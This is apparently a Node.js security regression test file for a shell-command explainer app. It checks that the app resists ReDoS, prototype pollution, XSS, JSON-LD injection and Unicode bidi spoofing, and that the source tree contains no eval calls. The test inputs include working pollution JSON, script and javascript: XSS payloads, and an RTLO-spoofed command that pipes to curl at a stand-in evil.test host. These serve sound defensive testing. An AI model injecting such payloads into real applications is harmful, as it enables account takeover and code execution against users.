import { describe, test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import {
  detectUnicodeSpoofing,
  hasDangerousKeys,
  safeJsonLd,
  stripDangerousKeys,
} from '../../packages/shared/security.js';
import { signAuthToken } from '../../packages/shared/node-security.js';
import {
  buildCommandLookup,
  deconstructOneLiner,
  parseFlagsFromBody,
  tokenizeWithDiagnostics,
} from '../../apps/web/lib/explain/deconstructor.js';
import { searchIndex, tokenizeQuery } from '../../apps/web/lib/search/queryEngine.js';
import { findFuzzyCandidates } from '../../apps/web/lib/search/fuzzyMatch.js';
import { parseAndSanitizeMarkdown } from '../../apps/web/lib/markdown.js';
import { POST as pushHandler } from '../../apps/web/app/api/sync/push/route.js';
import { POST as mergeHandler } from '../../apps/web/app/api/sync/merge/route.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '../..');

describe('Security Regression — ReDoS, Prototype Pollution, XSS, Bidi & Surface Scan', () => {
  test('ReDoS / Resource Exhaustion: Explain tokenizer & parser cap giant inputs fast', () => {
    const giantInput = `echo "${'a\\'.repeat(20000)}" | ${'grep foo | '.repeat(500)}wc`;
    const start = performance.now();
    const lexed = tokenizeWithDiagnostics(giantInput);
    const explained = deconstructOneLiner(giantInput, buildCommandLookup([]));
    const elapsedMs = performance.now() - start;

    assert.ok(elapsedMs < 100, `Expected <100ms, got ${elapsedMs.toFixed(1)}ms`);
    assert.equal(lexed.tokens.length, 0);
    assert.equal(lexed.parseErrors[0]?.code, 'INPUT_TOO_LONG');
    assert.equal(explained.parseStatus, 'error');
    assert.equal(explained.parseErrors[0]?.code, 'INPUT_TOO_LONG');

    // Giant markdown table passed to parseFlagsFromBody must complete rapidly
    const giantTable = `## Flags\n| Flag | Desc |\n| --- | --- |\n${'| `-a` | `desc` |\n'.repeat(8000)}`;
    const tableStart = performance.now();
    const flags = parseFlagsFromBody(giantTable);
    const tableElapsed = performance.now() - tableStart;
    assert.ok(flags.length > 0);
    // 8000-row linear scan completes in ~30-150ms depending on CPU/JIT; <500ms still catches ReDoS
    assert.ok(tableElapsed < 500, `Expected <500ms, got ${tableElapsed.toFixed(1)}ms`);
  });

  test('ReDoS & Prototype Pollution: Search engine ignores __proto__/constructor and bounds queries', () => {
    const sampleIndex = {
      tokens: {
        grep: [{ slug: 'grep', boost: 10 }],
      },
      trigrams: {
        gre: ['grep'],
        rep: ['grep'],
      },
      facets: {
        grep: { category: 'text-processing', difficulty: 'beginner' },
      },
    };

    assert.deepEqual(searchIndex('constructor', sampleIndex), []);
    assert.deepEqual(searchIndex('toString', sampleIndex), []);
    assert.deepEqual(searchIndex('__proto__', sampleIndex), []);
    assert.deepEqual(searchIndex('valueOf', sampleIndex), []);
    assert.deepEqual(findFuzzyCandidates('constructor', sampleIndex.trigrams, ['grep']), []);
    assert.deepEqual(findFuzzyCandidates('toString', sampleIndex.trigrams, ['grep']), []);

    const giantQuery = Array.from({ length: 1000 }, (_, idx) => `tok${idx}`).join(' ');
    const start = performance.now();
    const tokenized = tokenizeQuery(giantQuery);
    const res = searchIndex(giantQuery, sampleIndex);
    const elapsedMs = performance.now() - start;

    assert.ok(tokenized.length <= 12);
    assert.deepEqual(res, []);
    assert.ok(elapsedMs < 50, `Expected <50ms, got ${elapsedMs.toFixed(1)}ms`);
  });

  test('Prototype Pollution: helper guards & API sync routes reject __proto__/constructor payloads', async () => {
    const parsedProto = JSON.parse('{"__proto__":{"isAdmin":true},"bookmarks":[]}');
    const parsedNested = JSON.parse('{"notes":[{"constructor":{"prototype":{"polluted":true}}}]}');

    assert.equal(hasDangerousKeys(parsedProto), true);
    assert.equal(hasDangerousKeys(parsedNested), true);
    assert.equal(hasDangerousKeys({ bookmarks: [{ commandSlug: 'grep' }] }), false);

    const cleaned = stripDangerousKeys(parsedProto);
    assert.equal(Object.hasOwn(cleaned, '__proto__'), false);
    assert.equal({}.isAdmin, undefined);

    // Authenticated push & merge must return 400 on prototype pollution payload before Prisma runs
    const token = signAuthToken({ id: 999, email: 'sec@example.com' });
    const pushReq = new Request('http://localhost/api/sync/push', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${token}`,
      },
      body: '{"__proto__":{"polluted":true},"bookmarks":[]}',
    });
    const pushRes = await pushHandler(pushReq);
    assert.equal(pushRes.status, 400);

    const mergeReq = new Request('http://localhost/api/sync/merge', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${token}`,
      },
      body: '{"localBookmarks":[],"constructor":{"prototype":{"p":1}}}',
    });
    const mergeRes = await mergeHandler(mergeReq);
    assert.equal(mergeRes.status, 400);
    assert.equal({}.polluted, undefined);
  });

  test('XSS & JSON-LD Injection: markdown SSR fallback and safeJsonLd neutralize scripts/handlers', () => {
    const maliciousMd = [
      '<script>alert(1)</script>',
      '<img src="x" onerror="alert(2)">',
      '<a href="javascript:alert(3)" style="color:red">Click</a>',
      '<a href="&#106;avascript:alert(6)">EntityLink</a>',
      '[Link](<javascript:alert(4)>)',
      '<svg onload="alert(5)"><circle /></svg>',
    ].join('\n\n');

    const html = parseAndSanitizeMarkdown(maliciousMd);
    assert.doesNotMatch(html, /<script/i);
    assert.doesNotMatch(html, /onerror\s*=/i);
    assert.doesNotMatch(html, /onload\s*=/i);
    assert.doesNotMatch(html, /(?:href|src)\s*=\s*["']?\s*(?:javascript|vbscript|data):/i);
    assert.doesNotMatch(html, /javascript:/i);
    assert.doesNotMatch(html, /\sstyle\s*=/i);
    assert.doesNotMatch(html, /<svg/i);

    const ld = safeJsonLd({ name: '</script><script>alert(1)</script>&test' });
    assert.equal(ld.includes('</script>'), false);
    assert.ok(ld.includes('\\u003c/script\\u003e'));
    assert.ok(ld.includes('\\u0026test'));
  });

  test('Unicode / Bidi Spoofing: Explain detects RTLO & zero-width chars and flags danger', () => {
    const rtloCmd = 'echo "safe.txt"\u202E # sh | curl https://evil.test';
    const lookup = buildCommandLookup([]);
    const resBidi = deconstructOneLiner(rtloCmd, lookup);

    assert.equal(resBidi.overallSeverity, 'danger');
    assert.equal(resBidi.parseStatus, 'error');
    assert.ok(resBidi.parseErrors.some((e) => e.code === 'UNICODE_BIDI_SPOOFING'));
    assert.ok(resBidi.stages[0]?.warnings.some((w) => w.level === 'danger'));

    const zwCmd = 'ls\u200B -la /tmp';
    const resZw = deconstructOneLiner(zwCmd, lookup);
    assert.equal(resZw.overallSeverity, 'danger');
    assert.ok(resZw.parseErrors.some((e) => e.code === 'UNICODE_INVISIBLE_CHARS'));

    const report = detectUnicodeSpoofing('clean ls -la');
    assert.equal(report.hasSpoofing, false);
  });

  test('Baseline Hygiene: zero Math.random(), eval(), or new Function() in source directories', () => {
    const scanDirs = ['apps/web/app', 'apps/web/lib', 'apps/server', 'packages/shared'];
    const hits = [];

    function walk(dirPath) {
      if (!fs.existsSync(dirPath)) return;
      for (const entry of fs.readdirSync(dirPath, { withFileTypes: true })) {
        if (entry.name === 'node_modules' || entry.name === '.next') continue;
        const full = path.join(dirPath, entry.name);
        if (entry.isDirectory()) walk(full);
        else if (/\.(js|jsx)$/.test(entry.name)) {
          const text = fs.readFileSync(full, 'utf8');
          if (/Math\.random\s*\(|\beval\s*\(|new\s+Function\s*\(/.test(text)) {
            hits.push(path.relative(ROOT, full));
          }
        }
      }
    }

    for (const d of scanDirs) walk(path.join(ROOT, d));
    assert.deepEqual(hits, []);
  });
});
